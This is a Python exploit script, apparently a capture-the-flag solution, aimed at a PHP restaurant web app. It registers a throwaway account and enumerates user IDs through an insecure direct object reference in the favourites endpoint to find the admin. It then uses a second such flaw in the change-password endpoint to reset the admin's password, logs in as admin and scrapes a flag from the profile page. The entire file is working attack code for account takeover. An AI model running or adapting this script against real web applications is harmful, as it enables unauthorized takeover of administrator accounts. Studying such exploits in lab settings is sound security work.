import sys, re, json, uuid, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
def opener():
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
def call(op, p, data=None):
    if data is not None: data = urllib.parse.urlencode(data).encode()
    return op.open(base + p, data).read().decode(errors='replace')
me = opener()
user, pw = 'u' + uuid.uuid4().hex[:10], 'Pw-' + uuid.uuid4().hex[:10]
call(me, '/api/register.php', {'username': user, 'email': user + '@x.local', 'password': pw})
assert json.loads(call(me, '/api/login.php', {'username': user, 'password': pw}))['success']
# IDOR 1: favorites endpoint takes any userId -> find the admin's id
admin_id = None
for uid in range(1, 50):
    d = json.loads(call(me, '/api/get_favorite_restaurants.php?userId=%d' % uid))
    if d.get('success') and d['data']['username'] == 'admin':
        admin_id = uid; break
assert admin_id, 'admin not found'
# IDOR 2: change_password checks our old password but updates the row of POSTed userId
newpw = 'Pw-' + uuid.uuid4().hex[:10]
r = json.loads(call(me, '/api/change_password.php', {'oldPassword': pw, 'newPassword': newpw, 'confirmPassword': newpw, 'userId': admin_id}))
assert r['success'], r
adm = opener()
assert json.loads(call(adm, '/api/login.php', {'username': 'admin', 'password': newpw}))['success']
m = re.search(r'FLAG\{[^}]+\}', call(adm, '/profile.php'))
if not m: sys.exit(1)
print(m.group(0))
